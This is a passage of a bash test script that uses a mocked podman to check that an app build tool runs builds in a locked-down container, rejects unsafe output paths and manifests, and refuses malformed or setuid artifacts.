        printf '[Desktop Entry]\nType=Application\nType=Application\nName=Pomo\n' >"$out_host/share/pomo.desktop"
        ;;
      *)
        exit 1
        ;;
    esac
    exit 0
    ;;
  *)
    exit 1
    ;;
esac
EOF
chmod +x "$FAKE_BIN/podman"

run_mock_build() {
  local mode="$1"
  local src="$2"
  local dst="$3"
  shift 3
  PATH="$FAKE_BIN:$ROOT/bin:$PATH" \
    PODMAN_LOG="$PODMAN_LOG" \
    PODMAN_CALLS_LOG="$PODMAN_CALLS_LOG" \
    PODMAN_BUILD_LOG="$PODMAN_BUILD_LOG" \
    FAKE_BUILD_MODE="$mode" \
    FAKE_GOOD_ELF="$GOOD_ELF" \
    FAKE_PRIVATE_ELF="$PRIVATE_ELF" \
    FAKE_SHLIB_ELF="$SHLIB_ELF" \
    FAKE_RPATH_ELF="$RPATH_ELF" \
    FAKE_NOSECTIONS_ELF="$NOSECTIONS_ELF" \
    FAKE_APP_SRC="$src" \
    "$BUILD" "$src" "$dst" "$@"
}

# Invalid manifest is rejected before any podman subcommand (including image exists) is invoked.
rm -f "$PODMAN_LOG" "$PODMAN_CALLS_LOG"
OUT_BAD_MANIFEST="$TMPDIR/out-bad-manifest"
if run_mock_build valid "$BAD_PERM" "$OUT_BAD_MANIFEST" 2>/dev/null; then
  fail "build rejects invalid manifest before invoking podman"
fi
[[ ! -e $PODMAN_CALLS_LOG ]] || fail "podman was never invoked for invalid manifest" "$(cat "$PODMAN_CALLS_LOG")"
pass "build rejects invalid manifest before invoking podman"

# build uses python3 -I and never imports CWD tomllib.py.
rm -f "$HIJACK_MARKER"
OUT_CWD_HIJACK="$TMPDIR/out-cwd-hijack"
(cd "$CWD_HIJACK" && run_mock_build valid "." "$OUT_CWD_HIJACK")
[[ ! -e $HIJACK_MARKER ]] || fail "build uses python3 -I and never imports CWD tomllib.py"
pass "build uses python3 -I and resists CWD tomllib.py import hijacking"

# Output directory with symlink ancestor or '..' traversal is rejected before invoking podman.
rm -f "$PODMAN_CALLS_LOG"
mkdir -p "$TMPDIR/real-target"
ln -s "$TMPDIR/real-target" "$TMPDIR/link-parent"
if run_mock_build valid "$VALID_APP" "$TMPDIR/link-parent/out" 2>/dev/null; then
  fail "build rejects output directory with symlink ancestor"
fi
if run_mock_build valid "$VALID_APP" "$TMPDIR/link-parent/../out-dotdot" 2>/dev/null; then
  fail "build rejects output directory containing '..' segment"
fi
[[ ! -e $PODMAN_CALLS_LOG ]] || fail "podman was not invoked for symlink-ancestor or '..' output dir"
pass "build rejects output directory with symlink ancestor or '..' segment"

# Missing SDK image without --ensure-sdk fails; with --ensure-sdk builds image then builds app.
OUT_SDK="$TMPDIR/out-sdk"
SDK_BUILT_MARKER="$TMPDIR/sdk-built"
if FAKE_PODMAN_IMAGE_MISSING=1 FAKE_PODMAN_IMAGE_BUILT="$SDK_BUILT_MARKER" \
  run_mock_build valid "$VALID_APP" "$OUT_SDK" 2>/dev/null; then
  fail "build fails when SDK image is missing and --ensure-sdk is not passed"
fi
pass "build fails when SDK image is missing without --ensure-sdk"

if "$ROOT/bin/omarchy-hw-aarch64"; then
  if FAKE_PODMAN_IMAGE_MISSING=1 FAKE_PODMAN_IMAGE_BUILT="$SDK_BUILT_MARKER" \
    OMARCHY_APP_SDK_IMAGE="custom-sdk:test" \
    run_mock_build valid "$VALID_APP" "$OUT_SDK" --ensure-sdk 2>/dev/null; then
    fail "build --ensure-sdk refuses building x86_64 Containerfile on aarch64"
  fi
  [[ ! -f $SDK_BUILT_MARKER ]] || fail "--ensure-sdk does not invoke podman build on aarch64"
  pass "build --ensure-sdk refuses building x86_64 Containerfile on aarch64"
else
  FAKE_PODMAN_IMAGE_MISSING=1 FAKE_PODMAN_IMAGE_BUILT="$SDK_BUILT_MARKER" \
    OMARCHY_APP_SDK_IMAGE="custom-sdk:test" \
    run_mock_build valid "$VALID_APP" "$OUT_SDK" --ensure-sdk
  [[ -f $SDK_BUILT_MARKER ]] || fail "--ensure-sdk invokes podman build"
  grep -Fxq "custom-sdk:test" "$PODMAN_BUILD_LOG" || fail "--ensure-sdk respects OMARCHY_APP_SDK_IMAGE"
  pass "build --ensure-sdk builds missing SDK image and respects OMARCHY_APP_SDK_IMAGE"
fi

# Valid build: verify podman containment flags and output layout.
OUT_VALID="$TMPDIR/out-valid"
run_mock_build valid "$VALID_APP" "$OUT_VALID"

for flag in \
  "--rm" \
  "--pull=never" \
  "--http-proxy=false" \
  "--network=none" \
  "--cap-drop=ALL" \
  "--security-opt=no-new-privileges" \
  "--pids-limit=256" \
  "--memory=4g" \
  "--read-only" \
  "--userns=keep-id" \
  "--user"; do
  grep -Fxq -- "$flag" "$PODMAN_LOG" || fail "podman run passes containment flag $flag" "$(cat "$PODMAN_LOG")"
done
grep -Eq -- ":/src:ro$" "$PODMAN_LOG" || fail "podman mounts source read-only (:ro)" "$(cat "$PODMAN_LOG")"
grep -Eq -- "^/build:rw,nosuid,nodev" "$PODMAN_LOG" || fail "podman mounts /build tmpfs nosuid,nodev" "$(cat "$PODMAN_LOG")"
grep -Eq -- "^/tmp:rw,nosuid,nodev" "$PODMAN_LOG" || fail "podman mounts /tmp tmpfs nosuid,nodev" "$(cat "$PODMAN_LOG")"
pass "build invokes podman with strict offline rootless containment flags"

[[ -f $OUT_VALID/bin/pomo && -x $OUT_VALID/bin/pomo && ! -L $OUT_VALID/bin/pomo ]] || fail "build stages executable bin/pomo"
[[ -f $OUT_VALID/share/pomo.svg && -f $OUT_VALID/share/pomo.desktop ]] || fail "build stages share assets"
[[ -f $OUT_VALID/omarchy-app.toml && -f $OUT_VALID/abi.json ]] || fail "build stages manifest and abi.json"
jq -e 'type == "array" and length > 0 and all(.[]; type == "string")' "$OUT_VALID/abi.json" >/dev/null ||
  fail "abi.json is a JSON array of NEEDED shared libraries" "$(cat "$OUT_VALID/abi.json")"
if grep -q '^Exec=' "$OUT_VALID/share/pomo.desktop"; then
  fail "sanitized desktop file strips untrusted Exec=" "$(cat "$OUT_VALID/share/pomo.desktop")"
fi
grep -Fxq 'Icon=pomo' "$OUT_VALID/share/pomo.desktop" || fail "sanitized desktop file normalizes Icon="
grep -Fxq 'Terminal=false' "$OUT_VALID/share/pomo.desktop" || fail "sanitized desktop file forces Terminal=false"
pass "build produces verified staging layout, abi.json, and sanitized desktop metadata"

# Valid build under non-English locale (LANGUAGE=es) still parses readelf cleanly.
OUT_LOCALE="$TMPDIR/out-locale"
LANGUAGE=es run_mock_build valid "$VALID_APP" "$OUT_LOCALE"
[[ -f $OUT_LOCALE/bin/pomo && -f $OUT_LOCALE/abi.json ]] ||
  fail "build parses readelf output under non-English LANGUAGE=es"
jq -e 'type == "array" and length > 0' "$OUT_LOCALE/abi.json" >/dev/null ||
  fail "abi.json populated under non-English LANGUAGE=es"
pass "build pins readelf locale (passes under LANGUAGE=es)"

# GNUInstallDirs layout (share/icons/hicolor/scalable/apps + share/applications + licenses) normalizes cleanly.
OUT_GNU="$TMPDIR/out-gnu"
run_mock_build gnu-dirs "$VALID_APP" "$OUT_GNU"
[[ -f $OUT_GNU/bin/pomo && -f $OUT_GNU/share/pomo.svg && -f $OUT_GNU/share/pomo.desktop && -f $OUT_GNU/abi.json ]] ||
  fail "build normalizes GNUInstallDirs output layout"
pass "build accepts and normalizes GNUInstallDirs install layout"

# Host-side post-build verification rejects malicious/invalid artifacts without populating output dir.
for bad_mode in non-elf setuid symlink-bin nosections-elf bad-svg extra-file bad-desktop dup-type-desktop; do
  bad_out="$TMPDIR/out-$bad_mode"
  if run_mock_build "$bad_mode" "$VALID_APP" "$bad_out" 2>/dev/null; then
    fail "build post-verification rejects $bad_mode"
  fi
  [[ ! -e $bad_out/bin/pomo ]] || fail "failed build ($bad_mode) does not publish binary to output dir"
  pass "build post-verification rejects $bad_mode"
done

if [[ -f $PRIVATE_ELF ]]; then
  for cc_bad_mode in private-qt shared-lib rpath-elf; do
    bad_out="$TMPDIR/out-$cc_bad_mode"
    if run_mock_build "$cc_bad_mode" "$VALID_APP" "$bad_out" 2>/dev/null; then
      fail "build post-verification rejects $cc_bad_mode"
    fi
    [[ ! -e $bad_out/bin/pomo ]] || fail "failed build ($cc_bad_mode) does not publish binary"
    pass "build post-verification rejects $cc_bad_mode"
  done
else
  skip "cc not available to synthesize private-qt/shared-lib/rpath ELFs; skipping cc-dependent checks"
fi
